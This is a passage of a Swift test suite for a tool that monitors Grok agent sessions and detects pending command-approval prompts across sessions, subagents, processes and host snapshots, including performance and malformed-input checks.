            let nested = GrokTree(sessions: [
                GrokTree.asking(subagents: [GrokTree.child: "completed"]),
                Self.child(events: done, subagents: [GrokTree.inner: "running"]), Self.child(GrokTree.inner, events: events),
            ])
            #expect(try nested.read().all(prompt))
        }
    }

    /// One process holds every session opened in it, and its terminal shows
    /// any of them.
    @Test func anotherSessionOfTheProcessAtItsGateTakesApprove() throws {
        func seen(_ other: GrokTree.Session?, _ entry: GrokTree.Active) throws -> GrokTree.Seen {
            var tree = GrokTree(sessions: [GrokTree.asking()] + (other.map { [$0] } ?? []))
            tree.active = [entry, .init(id: GrokTree.mine)]
            return try tree.read()
        }
        let gate = Lines.asks(at: 50_000)
        let earlier = GrokTree.Active(id: GrokTree.other, opened: Lines.stamp(200))
        #expect(try seen(.init(id: GrokTree.other, events: gate), earlier).all(Self.behindSession))
        #expect(try seen(.init(id: GrokTree.other, project: "q", events: gate), earlier).all(Self.behindSession))
        // Its files cannot be found, or what it is called cannot be read.
        #expect(try seen(nil, earlier).all(Self.behindSession))
        // Its subagent's gate is drawn there as well.
        var tree = GrokTree(sessions: [
            GrokTree.asking(), .init(id: GrokTree.other, events: [Lines.ended(at: 1)], subagents: [GrokTree.child: "running"]),
            Self.child(events: gate),
        ])
        tree.active = [earlier, .init(id: GrokTree.mine)]
        #expect(try tree.read().all(Self.behindSession))

        // One not used yet, one that is done, and one in another terminal.
        for events in [[], Lines.unused, gate + Lines.answered(at: 51_000) + [Lines.ended(at: 52_000)]] {
            #expect(try seen(.init(id: GrokTree.other, events: events), earlier).all(Self.shown), "\(events)")
        }
        #expect(try seen(.init(id: GrokTree.other, events: gate), .init(id: GrokTree.other, pid: 77)).all(Self.shown))
        // An entry a crash left behind, whose number this process got.
        let stale = GrokTree.Active(id: GrokTree.other, opened: Lines.stamp(-7_200_000))
        #expect(try seen(.init(id: GrokTree.other, events: Lines.asks(at: -7_100_000)), stale).all(Self.shown))
    }

    /// A Grok that is killed never writes that its gate is gone. The session
    /// is opened again in a new process, and the gate from before is on no
    /// screen: not its own, not a subagent's, not another session's.
    @Test func aGateFromBeforeTheProcessIsOver() throws {
        let before = Lines.asks(at: -60_000)
        var tree = GrokTree(sessions: [
            GrokTree.asking(subagents: [GrokTree.child: "running"]), Self.child(events: before),
            .init(id: GrokTree.other, events: before + [Lines.event("mcp_config_resolved", at: 3)]),
        ])
        tree.active = [.init(id: GrokTree.other, opened: Lines.stamp(200)), .init(id: GrokTree.mine)]
        #expect(try tree.read().all(Self.shown))
        // Where nothing says when the process began, it may be up.
        tree.isOldHelper = true
        let seen = try tree.read()
        #expect(seen.row == Self.shown && seen.hostRow == Self.behindSubagent, "\(seen)")

        let own = try GrokTree(sessions: [GrokTree.asking(at: -60_000)]).read()
        #expect(own.all(nil), "\(own)")
    }

    /// The same on a host, where a file can also be left for a later
    /// snapshot. What the mirror has of it then is older, or nothing.
    @Test func aSubagentTheSnapshotDidNotReadMayBeAsking() throws {
        let child = "sessions/p/\(GrokTree.child)", mine = "sessions/p/\(GrokTree.mine)"
        let running = GrokTree.asking(subagents: [GrokTree.child: "running"])
        let quiet = GrokTree(sessions: [running, Self.child(events: [Lines.ended(at: 40_000)])])
        #expect(try quiet.read(before: quiet).hostRow == Self.shown)
        for path in ["\(child)/events.jsonl", child, "\(mine)/subagents", "\(mine)/subagents/\(GrokTree.inner)"] {
            for before in [nil, quiet] {
                let seen = try quiet.read(leftOut: [path], before: before)
                #expect(seen.hostRow == Self.behindSubagent && seen.hostPress?.prompt == Self.behindSubagent, "\(path) \(seen)")
                #expect(seen.hostPress?.asked == nil && seen.row == Self.shown, "\(path)")
            }
        }
        // Another session's subagents say nothing of this one's.
        #expect(try quiet.read(leftOut: ["sessions/p/\(GrokTree.other)/subagents"], before: quiet).hostRow == Self.shown)

        var beside = GrokTree(sessions: [GrokTree.asking(), .init(id: GrokTree.other, events: [Lines.ended(at: 40_000)])])
        beside.active = [.init(id: GrokTree.other, opened: Lines.stamp(200)), .init(id: GrokTree.mine)]
        #expect(try beside.read().hostRow == Self.shown)
        let seen = try beside.read(leftOut: ["sessions/p/\(GrokTree.other)/events.jsonl"], before: beside)
        #expect(seen.hostRow == Self.behindSession && seen.hostPress?.asked == nil, "\(seen)")
    }

    /// A home holds as many sessions as its owner likes, and lists as many
    /// as anybody's subagents. What was not read for the cost of it may be
    /// asking, and what was is not read again for another row.
    @Test func otherSessionsAreReadWithinABudget() throws {
        let events = [Lines.ended(at: 40_000)]
        let ids = (10..<14).map { "01a2a63c-0000-7000-8000-0000000000\($0)" }
        let children = Dictionary(uniqueKeysWithValues: ids.map { ($0, "completed") })
        let tree = GrokTree(
            sessions: [GrokTree.asking(subagents: children), .init(
                id: GrokTree.other, events: Lines.asks(at: 60_000), updates: [Lines.call("c1", "make test", at: 60_000)],
                subagents: children)] + ids.map { Self.child($0, events: events) })
        let root = FileManager.default.temporaryDirectory.appendingPathComponent("grok-budget-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: root) }
        try tree.write(to: root)
        let cost = events.joined(separator: "\n").utf8.count + 1
        for (bytes, prompt) in [(cost * 4, Self.shown), (cost * 4 - 1, Self.behindSubagent)] {
            let sessions = GrokSessions(root: root, isLive: { _, _ in true }, bytes: bytes)
            for id in [GrokTree.mine, GrokTree.other] {
                let directory = root.appendingPathComponent("sessions/p/\(id)")
                #expect(sessions.waiting(in: directory, id: id)?.prompt == prompt, "\(bytes) \(id)")
            }
        }
    }

    /// Every row of a home may have the same crowd of subagents behind it,
    /// and the list of open sessions may name thousands. Each row once walked
    /// through all of both for itself, and on a host that kept every other
    /// home waiting. One pass looks at each of them once.
    @Test func whatRowsShareIsLookedAtOnce() throws {
        let count = 300
        func id(_ kind: Int, _ number: Int) -> String {
            String(format: "01a2a63c-0000-7000-8000-%04d%08d", kind, number)
        }
        func cost(isShared: Bool) throws -> (seconds: TimeInterval, offered: Int) {
            let asking = (0..<count).map { number in
                GrokTree.Session(
                    id: id(1, number), events: Lines.asks(at: 60_000), updates: [Lines.call("c1", "make test", at: 60_000)],
                    subagents: isShared ? [id(2, 0): "completed"] : [:])
            }
            let crowd = Dictionary(uniqueKeysWithValues: (1..<count).map { (id(2, $0), "completed") })
            let quiet = (0..<count).map { number in
                Self.child(id(2, number), events: [Lines.ended(at: 40_000)], subagents: number == 0 ? crowd : [:])
            }
            // Open in no process that is named, as an old Grok lists them.
            let listed = (0..<(isShared ? 50_000 : 0)).map { "x\($0)" } + asking.map(\.id)
            let root = FileManager.default.temporaryDirectory.appendingPathComponent("grok-cost-\(UUID().uuidString)")
            defer { try? FileManager.default.removeItem(at: root) }
            try GrokTree(
                sessions: asking + quiet, active: nil,
                extra: ["active_sessions.json": try JSONSerialization.data(withJSONObject: listed)]).write(to: root)
            var rows: [AgentSession] = []
            let seconds = processorSeconds {
                rows = GrokBuildMonitor.discover(root: root, now: .now, isLive: { _, _ in true }, isNamed: { _ in false })
            }
            return (seconds, rows.filter { $0.status == .waitingApproval(command: Self.shown) }.count)
        }
        let apart = try cost(isShared: false), together = try cost(isShared: true)
        #expect(apart.offered == count && together.offered == count)
        #expect(together.seconds < 3 * apart.seconds + 1, "\(together.seconds) s, against \(apart.seconds) s")
    }

    /// The id a summary gives its session is looked up at a press, and on a
    /// host no snapshot lands meanwhile. One too long to be an id is none, as
    /// it is for the row.
    @Test func anIdOfAnyLengthIsNotLookedUp() throws {
        let long = "a" + String(repeating: "\u{0301}\u{0316}", count: 100_000)
        var tree = GrokTree(sessions: [GrokTree.asking()])
        tree.sessions[0].name = long
        let root = FileManager.default.temporaryDirectory.appendingPathComponent("grok-name-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: root) }
        try tree.write(to: root)
        var press: WaitingCall?
        let seconds = processorSeconds {
            press = GrokAnswerCheck.waiting(sessionID: StableID.uuid(for: GrokTree.mine), root: root, isLive: { _, _ in true })
        }
        #expect(seconds < 1 && press?.prompt == Self.shown, "\(seconds) s")
    }

    /// Subagents of each other are none that Grok wrote down, nor is one
    /// below another as far as anybody cares to go.
    @Test func aTangleOfSubagentsMayBeAsking() throws {
        let quiet = [Lines.ended(at: 40_000)]
        func ids(_ count: Int) -> [String] { (0..<count).map { String(format: "01a2a63c-0000-7000-8000-%012d", 100 + $0) } }
        func seen(_ line: [String], last: [String: String] = [:]) throws -> GrokTree.Seen {
            try GrokTree(sessions: [GrokTree.asking(subagents: [line[0]: "completed"])] + line.enumerated().map { index, id in
                Self.child(id, events: quiet, subagents: index + 1 < line.count ? [line[index + 1]: "completed"] : last)
            }).read()
        }
        #expect(try seen(ids(5)).all(Self.shown))
        #expect(try seen(ids(5), last: [ids(5)[1]: "completed"]).all(Self.behindSubagent))
        #expect(try seen(ids(100)).all(Self.behindSubagent))
    }

    /// Which sessions a process has is told from a file as well. With none
    /// there, no session is open and no terminal is found to answer in.
    @Test func aSessionListThatCannotBeReadSaysNothing() throws {
        var tree = GrokTree(sessions: [GrokTree.asking()])
        #expect(try tree.read().all(Self.shown))
        tree.active = nil
        for list in ["[{", "{}", #"["\u0"]"#, ""] {
            tree.extra = ["active_sessions.json": Data(list.utf8)]
            let press = try tree.read().press
            #expect(press?.prompt == Self.behindSession && press?.asked == nil, "\(list) \(String(describing: press))")
        }
        tree.extra = [:]
        let seen = try tree.read()
        #expect(seen.row == nil && seen.press?.prompt == Self.shown, "\(seen)")
    }
}
